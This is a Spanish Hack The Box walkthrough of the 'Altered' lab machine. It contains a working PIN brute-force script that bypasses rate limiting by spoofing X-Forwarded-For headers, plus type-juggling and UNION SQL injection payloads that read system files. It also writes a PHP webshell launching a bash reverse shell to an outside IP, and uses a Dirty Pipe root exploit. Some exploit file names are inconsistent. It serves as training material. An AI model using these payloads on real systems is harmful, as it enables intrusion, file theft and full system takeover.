___
Tags: #htb #cwes #sqlinyection #TypeJuggling #DirtyPipe
___

# Altered

## Información General

**- Dificultad:** Hard <br>
**- Sistema operativo:** <br>
**- Fecha de resolución:** 27/10/2026 <br>
**- Enlace:** [Altered](https://app.hackthebox.com/machines/Altered)

## Listado de Vulnerabilidades Identificadas

- **Inyección SQL (SQLi) por UNION y Escritura de Archivos:** Permite manipular consultas en el parámetro `id` e interactuar con el sistema de archivos del servidor mediante `INTO OUTFILE` y la función `load_file()`.
    
- **PHP Type Juggling:** Una debilidad lógica derivada de usar comparaciones laxas (🟰🟰) en lugar de estrictas (🟰🟰🟰), permitiendo omitir o burlar la validación del hash secreto (`secret=true`) en formato JSON.
    
- **Vulnerabilidad de Escalada de Privilegios Locales (Dirty Pipe - CVE-2022-0847):** Un fallo crítico en el núcleo de Linux (versión 5.16.0) debido a una mala gestión en los búferes de los _pipes_ mediante la función `splice()`, lo que posibilita sobrescribir datos en archivos protegidos de solo lectura para obtener acceso como `root`.

## Reconocimiento

**HTB** nos proporciona la ip de la máquina objetivo **10.129.227.109**

### Ping

Dependiendo del resultado podemos deducir si es una máquina linux o window, por ejemplo:

```
ping -c 1 10.129.227.109
```

<p align="center">
<img src="images/Altered linux.png" width="600" alt="Resultado de Nmap">
</p>

**Su ttl es 63. Por tanto, es Linux**

## Enumeración

### Escaneo de puertos abiertos

#### Escaneo de puerto TCP

El comando que uso con nmap es:

```
sudo nmap -p- --open -sS -sC -sV --min-rate 2000 -n -Pn 10.129.227.109
```

<p align="center">
<img src="images/Altered nmap.png" width="600" alt="Resultado de Nmap">
</p>

| Open port | Service | Version                         |
| --------- | ------- | ------------------------------- |
| 22        | ssh     | OpenSSH 8.2p1 Ubuntu 4ubuntu0.4 |
| 80        | http    | nginx 1.18.0                    |

### HTTP - 80

#### Enumeración

Visitando la pagina http nos encontramos lo siguiente, se prueba un usuario al azar y me sale el aviso de **invalid username**.

<p align="center">
<img src="images/Altered uhc player dash.png" width="600" alt="Resultado de Nmap">
</p>

También, lo quise probar con un usuario típico admin, y me cambia el aviso a **invalid password**

<p align="center">
<img src="images/Altered uhc.png" width="600" alt="Resultado de Nmap">
</p>

También uso la herramienta **Wappalyzer** en que se puede comprobar que la web usa el framework **laravel** y como lenguaje de programación como **php** 

<p align="center">
<img src="images/Altered wappalyzer.png" width="600" alt="Resultado de Nmap">
</p>

**¿Que es el framework Laravel?**

**Laravel** es un framework de desarrollo web en PHP de código abierto que facilita y acelera la creación de aplicaciones robustas mediante una arquitectura **MVC (Modelo-Vista-Controlador)** elegante y expresiva. Ofrece una estructura limpia y un ecosistema completo con herramientas integradas para manejar tareas complejas de forma nativa —como autenticación de usuarios, migraciones de bases de datos, enrutamiento, ORM (Eloquent) y colas de trabajos—, permitiendo a los desarrolladores centrarse en la lógica de negocio sin tener que reinventar la rueda en cada proyecto.

Continuando con la página tiene un botón **Forgot Password?** e ingresamos el usuario **Admin**

<p align="center">
<img src="images/Altered admin.png" width="600" alt="Resultado de Nmap">
</p>

Estudiando un poco como funciona el cambio de contraseña de un usuario, junto a la IA desarrollo un script para llevar acabo este objetivo.

<p align="center">
<img src="images/Altered pin.png" width="600" alt="Resultado de Nmap">
</p>

#### Explotacion

Este script realiza un ataque de fuerza bruta multihilo altamente eficiente contra un endpoint de recuperación basado en PIN, utilizando la librería `concurrent.futures` para lanzar hasta 200 peticiones simultáneas en paralelo (`max_workers=200`) y eludir los bloqueos por límite de tasa (_rate limiting_) mediante la inyección de direcciones IP aleatorias en la cabecera `X-Forwarded-For` generadas por la función `rand_ip()`. Mientras mantiene la validez de la sesión enviando las cookies de Laravel (`XSRF-TOKEN` y `laravel_session`), el script evalúa dinámicamente las respuestas HTTP buscando la ausencia de mensajes restrictivos de error («Invalid» o «Be sure to use»), lo que le permite identificar, capturar e imprimir de forma instantánea el PIN correcto junto con la respuesta privilegiada del servidor.

```python
from concurrent.futures import ThreadPoolExecutor, as_completed
import random
import requests
import sys

# Configuración del objetivo
URL = "http://<ipobjetivo>/api/resettoken" 

# Cookies de sesión extraídas de tu navegador
COOKIES = {
    "XSRF-TOKEN": "<XSRF-TOKEN>",
    "laravel_session": "<token laravel_session>"
}

def rand_ip():
    """Genera una IP aleatoria para la cabecera X-Forwarded-For"""
    return f"{random.randint(1, 223)}.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(1, 254)}"

def try_pin(pin_int):
    """Prueba un PIN específico con una IP aleatoria y retorna el resultado si es válido"""
    pin_str = f"{pin_int:04d}"
    data = {
        "name": "admin",
        "pin": pin_str
    }
    
    fake_ip = rand_ip()
    headers = {
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": "http://<ipobjetivo>",
        "Referer": "http://<ipobjetivo>/reset",
        "Connection": "keep-alive",
        "X-Forwarded-For": fake_ip
    }
    
    try:
        response = requests.post(URL, data=data, cookies=COOKIES, headers=headers, timeout=5)
        
        # Comprobamos si la respuesta NO contiene los errores típicos de fallo
        if "Invalid" not in response.text and "Be sure to use" not in response.text and response.status_code == 200:
            return pin_str, response.text
            
    except requests.exceptions.RequestException:
        pass
        
    return None, None

def main():
    print("[*] Iniciando fuerza bruta multihilo en Python (200 workers)...")
    
    pins = range(10000)
    found = False
    
    # ThreadPoolExecutor maneja los hilos de manera idéntica a Ruby
    with ThreadPoolExecutor(max_workers=200) as executor:
        future_to_pin = {executor.submit(try_pin, pin): pin for pin in pins}
        
        for future in as_completed(future_to_pin):
            pin_str, resp_text = future.result()
            if pin_str:
                print(f"\n\n[+] ¡PIN ENCONTRADO! El PIN correcto es: {pin_str}")
                print(f"[+] Respuesta completa:\n{resp_text}")
                found = True
                # Cancelar tareas pendientes y salir inmediatamente
                executor.shutdown(wait=False, cancel_futures=True)
                sys.exit(0)
            
            pin = future_to_pin[future]
            if pin % 500 == 0:
                print(f"[*] Progreso: evaluando bloques cerca del PIN {pin:04d}...", end="\r")

    if not found:
        print("\n[-] Búsqueda finalizada sin éxito en el rango completo.")

if __name__ == "__main__":
    main()
```

Obtenemos el pin correcto

<p align="center">
<img src="images/Altered pin123.png" width="600" alt="Resultado de Nmap">
</p>

La cosa es que esta pagina presenta otra vulnerabilidad grave, y es que el pin no se valida en la base de datos. Ya que me permite usarlo otra vez para acceder a esta nueva función de la pagina.

<p align="center">
<img src="images/Altered change pass.png" width="600" alt="Resultado de Nmap">
</p>

Una vez logrado el cambio de contraseña del usuario **Admin** intentamos loguearnos.

<p align="center">
<img src="images/Altered password cahnged.png" width="600" alt="Resultado de Nmap">
</p>

## Shell como www-data

### Enumeración

Una vez logueado, obtenemos información de los usuarios estrellas de UHC.

<p align="center">
<img src="images/Altered uhcplayer.png" width="600" alt="Resultado de Nmap">
</p>

- **big0us**: Big0us es un hombre misterioso; no se sabe mucho sobre él y, dado que ganó el primer torneo de la temporada 1 de UHC, apenas existe material audiovisual que otros puedan analizar. Lo único que los jugadores pueden averiguar sobre él es lo que aparece en su blog, además del hecho de que sabe usar trucos (hacks).

+ **celesian**: Celesian es un *pentester*, cazador de vulnerabilidades y una superestrella de UHC de origen brasileño. Antes de la primera temporada de UHC, se trataba de un torneo semanal; de los 37 torneos celebrados, Celesian ganó 11. Además, se encuentra entre los 25 mejores a nivel mundial en HackTheBox y, actualmente, ocupa el primer puesto entre los usuarios brasileños en dicha plataforma.

* **Luska**: es uno de los clasificados más jóvenes de UHC, con 17 años. Es un prometedor hacker brasileño que lleva un año estudiando ciberseguridad y jugando a UHC desde que yo mismo estaba empezando.

* **tinyb0y**: es la primera persona no brasileña en clasificarse para UHC. Es administrador de sistemas y especialista en defensa (blue teamer) de la India, y también aspira a dedicarse al ámbito de la ofensiva (red teamer). Dada su experiencia en defensa, no resulta sorprendente que ganara la prueba que consistía en realizar ingeniería inversa de malware.

* **o-tafe**: O-Tafe es un estudiante de 20 años en la Universidad de Birmingham.

* **watchdog**: Watchdog es un hacker y desarrollador entusiasta de Inglaterra.

* **mydonut**: Mydonut es un franco-canadiense al que le encantan los «timbits». Para él, el *hacking* es principalmente una afición, ya que hace poco comenzó a estudiar informática en la universidad. Dicho esto, ha demostrado tener una gran capacidad de aprendizaje y desenvolverse bien bajo presión, tras haber ganado tanto los torneos UHC como los HTB Battleground.

* **Bee**: es el ganador más reciente de UHC. Si hablaras con él en persona, jamás adivinarías que el inglés no es su lengua materna.

* **admin**: Esta cuenta fue creada para la versión de HTB de la máquina.

Se usará burpsuite para capturar el trafico de alguno de estos usuarios. 

Mediante la interceptación del tráfico en Burp Suite, se puede observar y analizar la estructura del endpoint en la petición `GET /api/getprofile`, la cual está compuesta por el parámetro de identificación del usuario (`id=1`) acompañado de un parámetro de seguridad (`secret=`) que muestra una cadena de 32 caracteres correspondiente a un hash MD5. Este descubrimiento inicial revela cómo la aplicación espera un mecanismo de control de integridad basado en hashes para autenticar la solicitud y devolver con éxito la información del perfil del usuario con un código de estado HTTP 200 OK.

<p align="center">
<img src="images/Altered.png" width="600" alt="Resultado de Nmap">
</p>

En la primera prueba, se observa una petición donde se mantiene el identificador original (`id=1`) pero se altera el parámetro del secreto introduciendo un texto arbitrario (`secret=sdas`), lo que da como resultado una respuesta del servidor que muestra el mensaje de advertencia `Tampered user input detected`.

<p align="center">
<img src="images/Altered sda.png" width="600" alt="Resultado de Nmap">
</p>

En la segunda prueba, se mantiene el hash secreto original pero se cambia únicamente el parámetro de identificación (`id=9`), obteniendo nuevamente la misma respuesta de error con el texto `Tampered user input detected`, lo que confirma que el hash está fuertemente vinculado a un ID específico y no es válido al alterar los parámetros de forma independiente.

<p align="center">
<img src="images/Altered cosas.png" width="600" alt="Resultado de Nmap">
</p>

#### ¿Que es PHP Type Juggling?

<p align="center">
<img src="images/Altered php.png" width="600" alt="Resultado de Nmap">
</p>

#### ¿Como entender de forma práctica Type Juggling?

Basándonos en la consola interactiva de PHP (`php -a`) mostrada en la imagen, podemos comprender con total claridad cómo opera la vulnerabilidad de **PHP Type Juggling** y por qué el uso de operadores laxos en la lógica del backend permite eludir los mecanismos de seguridad:

<p align="center">
<img src="images/Altered pracica.png" width="600" alt="Resultado de Nmap">
<img src="images/Altered php-a.png" width="600" alt="Resultado de Nmap">
</p>

### Explotación

<p align="center">
<img src="images/Altered explciasdiadd.png" width="600" alt="Resultado de Nmap">
<img src="images/Altered 1.png" width="600" alt="Resultado de Nmap">
</p>

```
GET /api/getprofile HTTP/1.1

Content-Type: application/json

{"id":1,"secret":true}
```

<p align="center">
<img src="images/Altered 2.png" width="600" alt="Resultado de Nmap">
</p>

#### SQLI

Como se observa en la imagen, al enviar una petición con el campo `id` completamente vacío combinado con el valor booleano del bypass de Type Juggling (`"secret":true`), el servidor web devuelve un código de estado `500 Internal Server Error` acompañado de un mensaje genérico de error en el cuerpo. Este comportamiento demuestra que los datos lograron sortear las validaciones previas de la aplicación, pero la ausencia de un valor válido en el parámetro provocó que la consulta o la lógica del backend colapsara con una excepción no controlada.

```json
{"id":"","secret":true}
```

<p align="center">
<img src="images/Altered 500.png" width="600" alt="Resultado de Nmap">
</p>

El payload `6 or 1=1-- -` introducido en el campo `id` aprovecha una vulnerabilidad de inyección SQL modificando la lógica con la que el backend construye la consulta en la base de datos. El valor numérico `6` sirve como referencia inicial, la condición `or 1=1` introduce una evaluación lógica que siempre se cumple independientemente del usuario, y los caracteres `-- -` actúan como un comentario SQL que anula y descarta cualquier instrucción que viniera a continuación en la sentencia original. Gracias a esto, el motor de la base de datos procesa la consulta de forma válida, permitiendo que el servidor responda con un `200 OK` y entregue la información del perfil sin restricciones.

```json
{"id":"6 or 1=1-- -","secret":true}
```

<p align="center">
<img src="images/Altered sqli2.png" width="600" alt="Resultado de Nmap">
</p>

**¿Por qué se pone un `0` antes de `union select`?** Se coloca un `0` (o cualquier valor de ID que no exista en la base de datos) para asegurar que la consulta original del servidor no devuelva ningún registro real. Como los IDs legítimos suelen comenzar desde el `1`, buscar un ID inexistente evita que se mezclen resultados y permite que la consulta `UNION` actúe de forma limpia, haciendo que la aplicación procese y devuelva los datos inyectados.

**¿Qué significa que en la respuesta aparezca un `3`?** El número `3` en el cuerpo de la respuesta indica que la aplicación web está reflejando en pantalla el contenido correspondiente a la **tercera columna** de tu consulta `UNION SELECT 1,2,3`. Esto es una fase clave en el descubrimiento por `UNION SQLi`: al ver que se imprime el `3`, identificas con precisión qué posición de la consulta es visible para el usuario, lo que te permitirá sustituir ese número en futuras peticiones por funciones o tablas de la base de datos (como extraer versiones, nombres de tablas o credenciales) para exfiltrar información.

```json
{"id":"0 union select 1,2,3-- -","secret":true}
```

<p align="center">
<img src="images/Altered 3.png" width="600" alt="Resultado de Nmap">
</p>

Se muestra la exfiltración de información mediante una inyección SQL de tipo `UNION`, donde se introduce la función `database()` en la tercera posición de la consulta junto con el bypass de Type Juggling (`"secret": true`). El servidor procesa satisfactoriamente la petición devolviendo un código `200 OK` y reflejando en el cuerpo de la respuesta el resultado `uhc`, lo que revela el nombre de la base de datos activa en el sistema.

```json
{"id":"0 union select 1,2,database()-- -","secret":true}
```

<p align="center">
<img src="images/Altered uhc-1.png" width="600" alt="Resultado de Nmap">
</p>

Se muestra la consulta de información del sistema mediante la función `version()` colocada en la tercera posición del payload `UNION SELECT` junto con el parámetro `"secret": true`. Al procesarse la solicitud, el servidor responde con un código `200 OK` y devuelve en el cuerpo la cadena `8.0.28-0ubuntu0.20.04.3`, lo que permite identificar la versión exacta del motor de base de datos MySQL/MariaDB y la distribución del sistema operativo subyacente.

```
{"id":"0 union select 1,2,version()-- -","secret":true}
```

<p align="center">
<img src="images/Altered ubuntu.png" width="600" alt="Resultado de Nmap">
</p>

En esta captura se ilustra la continuación de la exfiltración mediante `UNION SQLi`, utilizando la función `user()` en la tercera posición del payload junto con el parámetro de bypass `"secret": true`. El servidor web procesa correctamente la solicitud devolviendo un código `200 OK` y muestra en el cuerpo de la respuesta `uhc@localhost`, lo que revela el usuario actual y el host con los que la aplicación se está autenticando en el sistema de base de datos.

```
{"id":"0 union select 1,2,user()-- -","secret":true}
```

<p align="center">
<img src="images/Altered uhclocalhost.png" width="600" alt="Resultado de Nmap">
</p>

Se presenta la exfiltración exitosa del archivo de configuración del sistema operativo `/etc/passwd` mediante una inyección SQL de tipo `UNION`, empleando la función `load_file('/etc/passwd')` en la tercera posición junto con el bypass de Type Juggling (`"secret": true`). El servidor procesa la solicitud de forma correcta devolviendo un código `200 OK` y expone en el cuerpo de la respuesta la lista completa de usuarios del sistema, sus identificadores numéricos y sus intérpretes de comandos asignados, lo que confirma que la base de datos cuenta con privilegios de lectura sobre los archivos locales.

```
{"id":"0 union select 1,2,load_file('/etc/passwd')-- -","secret":true}
```

<p align="center">
<img src="images/Altered etcpasswd.png" width="600" alt="Resultado de Nmap">
</p>

Se muestra la exfiltración exitosa de la bandera de usuario (`user.txt`) mediante la función `load_file('/home/htb/user.txt')` ubicada en la tercera posición del payload de `UNION SQLi`, combinada con el bypass de Type Juggling (`"secret": true`). El servidor procesa la petición devolviendo un código `200 OK` y refleja directamente en el cuerpo de la respuesta el contenido de la flag (`55c48f754e8b4214066f4fdfbf7926d1`), completando así el acceso a la información restringida.

```
{"id":"0 union select 1,2,load_file('/home/htb/user.txt')-- -","secret":true}
```

<p align="center">
<img src="images/Altered user.txt.png" width="600" alt="Resultado de Nmap">
</p>

Se muestra la exfiltración exitosa del archivo de configuración de Nginx (`/etc/nginx/sites-enabled/default`) mediante una inyección SQL de tipo `UNION` combinada con la función `load_file()` y el bypass de _Type Juggling_ (`"secret": true`). El servidor web procesa la solicitud devolviendo un código `200 OK` y expone en el cuerpo de la respuesta el contenido íntegro del archivo de configuración, lo cual resulta fundamental en la fase de reconocimiento al revelar la ruta raíz exacta del sitio web (`/srv/altered/public`), permitiendo identificar con precisión dónde ubicar futuras webshells para conseguir la ejecución remota de comandos.

```
{"id":"0 union select 1,2,load_file('/etc/nginx/sites-enabled/default')-- -","secret":true}
```

<p align="center">
<img src="images/Altered rce.png" width="600" alt="Resultado de Nmap">
</p>

#### Lectura de archivo

Ese payload inyecta la función `phpinfo()` mediante una consulta SQL con `UNION SELECT` y la guarda como un archivo PHP (`empe-info.php`) en el directorio público del servidor usando `INTO OUTFILE`. Al visitar esa dirección web en el navegador, el servidor interpreta y ejecuta el código PHP incrustado, mostrando en pantalla la tabla detallada con la versión y la configuración completa del entorno.

```
{"id":"0 union select 1,2,'<?php phpinfo(); ?>' into outfile '/srv/altered/public/empe-info.php';-- -", "secret":true}
```

<p align="center">
<img src="images/Altered servereerror.png" width="600" alt="Resultado de Nmap">
</p>

Si visito la url `http://10.129.227.109/empe-info.php` se podrá leer la version de php

<p align="center">
<img src="images/Altered php-1.png" width="600" alt="Resultado de Nmap">
</p>

#### Obtener RCE

Este comando toma una instrucción típica de _reverse shell_ en Bash diseñada para conectar la máquina objetivo con la dirección IP `10.10.14.157` en el puerto `4445`, y la redirige mediante una tubería (`|`) hacia la utilidad `base64` para codificar todo el texto en una cadena segura; esto se utiliza habitualmente en pruebas de penetración para evitar conflictos de comillas, caracteres especiales o errores de sintaxis al insertar cargas maliciosas dentro de consultas SQL o peticiones web.

```
echo "bash -c 'bash -i >& /dev/tcp/10.10.14.157/4445 0>&1'" | base64
```

_YmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC4xNTcvNDQ0NSAwPiYxJwo=_

Este payload JSON aprovecha una vulnerabilidad de inyección SQL mediante la cláusula `UNION` para escribir un archivo PHP malicioso (`shell2.php`) directamente en la ruta raíz del servidor web (`/srv/altered/public`), empleando el truco de tipo `"secret": true` para sortear la lógica de validación de la aplicación. El archivo creado contiene código PHP que utiliza `base64_decode` para decodificar y ejecutar de forma dinámica un comando de shell inverso a través de la función `system()`, logrando así la ejecución remota de comandos en el sistema.

```
{
  "id": "0 union select 1,2,'<?php system(base64_decode(\"YmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC4xNTcvNDQ0NSAwPiYxJwo=\")); ?>' into outfile '/srv/altered/public/shell2.php'-- -",
  "secret": true
}
```

<p align="center">
<img src="images/Altered request.png" width="600" alt="Resultado de Nmap">
</p>

Se observa la culminación exitosa del ataque, donde al realizar una petición HTTP con `curl` hacia el archivo malicioso `shell2.php` previamente plantado en el servidor, este ejecuta el código PHP que dispara de inmediato la _reverse shell_ hacia mi Netcat en escucha, estableciendo una sesión interactiva con el usuario `www-data`. Al escribir el comando `whoami` en la consola, se confirma el acceso remoto completo al sistema, mientras que la ventana inferior muestra que el `curl` original devuelve un error `504 Gateway Time-out` debido a que la conexión se ha quedado ocupada y activa en la shell inversa

```
nc -lvnp 4445

curl http://10.129.227.109/shell2.php
```

<p align="center">
<img src="images/Altered whoami.png" width="600" alt="Resultado de Nmap">
</p>

#### TTY

Una vez conseguido una shell, llevaremos acabo el TTY realizando los siguiente:

```
script /dev/null -c bash
```

**control z**

```
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
```

```
stty rows 44 columns 184
```

<p align="center">
<img src="images/Altered tty.png" width="600" alt="Resultado de Nmap">
</p>

## Shell como root

Se llevará acabo este comando para saber que version del kernel tiene:

```
uname -a
```

Este kernel es vulnerable a **Dirty Pipe** (`CVE-2022-0847`), una conocida vulnerabilidad de escalada de privilegios locales que afecta a las versiones del núcleo de Linux comprendidas entre la 5.8 y anteriores a la 5.16.11. El fallo se origina por una mala gestión en los búferes de los _pipes_ al utilizar la función `splice()`, lo que permite a un usuario sin privilegios escribir y sobrescribir datos en archivos del sistema que normalmente son de solo lectura (como binarios SUID o archivos de configuración protegidos), logrando así modificar el contenido del búfer en la caché de páginas y obtener acceso de superusuario (`root`) de forma rápida y directa.

<p align="center">
<img src="images/Altered uname -a.png" width="600" alt="Resultado de Nmap">
</p>

Para llevar acabo la explotación se descargará el siguiente [exploit](https://raw.githubusercontent.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits/main/exploit-2.c)

```
wget https://raw.githubusercontent.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits/main/exploit-2.c
```

<p align="center">
<img src="images/Altered gr.png" width="600" alt="Resultado de Nmap">
</p>

A continuación se debe compilar el archivo con el siguiente comando:

Compilar de forma estática mediante el parámetro `-static` en `gcc` significa que el proceso de compilación empaqueta e incrusta todas las dependencias y librerías necesarias (como las funciones de la biblioteca estándar de C) directamente dentro del propio archivo binario ejecutable, en lugar de dejar que dependa de archivos externos instalados en el sistema operativo. Esto hace que el programa sea completamente autónomo, permitiéndote ejecutarlo en la máquina víctima sin importar que esta cuente con una versión de GLIBC más antigua u obsoleta, ya que el binario ya lleva consigo todo lo que necesita para funcionar sin generar errores de compatibilidad.

```
gcc exploit.c -o exploit-static -static
```

<p align="center">
<img src="images/Altered static.png" width="600" alt="Resultado de Nmap">
</p>

Este mismo archivo se debe trasladar a la maquina objetivo `python -m http.server 80 ` y se descargará con el siguiente comando `wget http://10.10.14.157/exploit-2`

<p align="center">
<img src="images/Altered exploit2.png" width="600" alt="Resultado de Nmap">
</p>

Le damos permiso de ejecución al archivo recién descargado `chmod +x exploit-static`, luego para se usará el siguiente comando para su ejecución `./exploit-static /usr/bin/pkexec`

<p align="center">
<img src="images/Altered flag.png" width="600" alt="Resultado de Nmap">
</p>

Se obtendrá la flag de root **eab7ba229f9db60e321b2314de1ecc5c**

## Conclusión

Esta máquina se centra en la explotación de una debilidad lógica de _Type Juggling_ en formato JSON para superar controles de seguridad, combinada con una inyección SQL basada en `UNION` que permite la lectura arbitraria de archivos del sistema y la escritura de una _webshell_ PHP para conseguir la ejecución remota de comandos como el usuario `www-data`. Finalmente, la escalada de privilegios hasta `root` se completa aprovechando la conocida vulnerabilidad de núcleo _Dirty Pipe_ (`CVE-2022-0847`), compilando de forma estática un exploit en C para evitar incompatibilidades de versiones con `GLIBC` y sobrescribir binarios protegidos.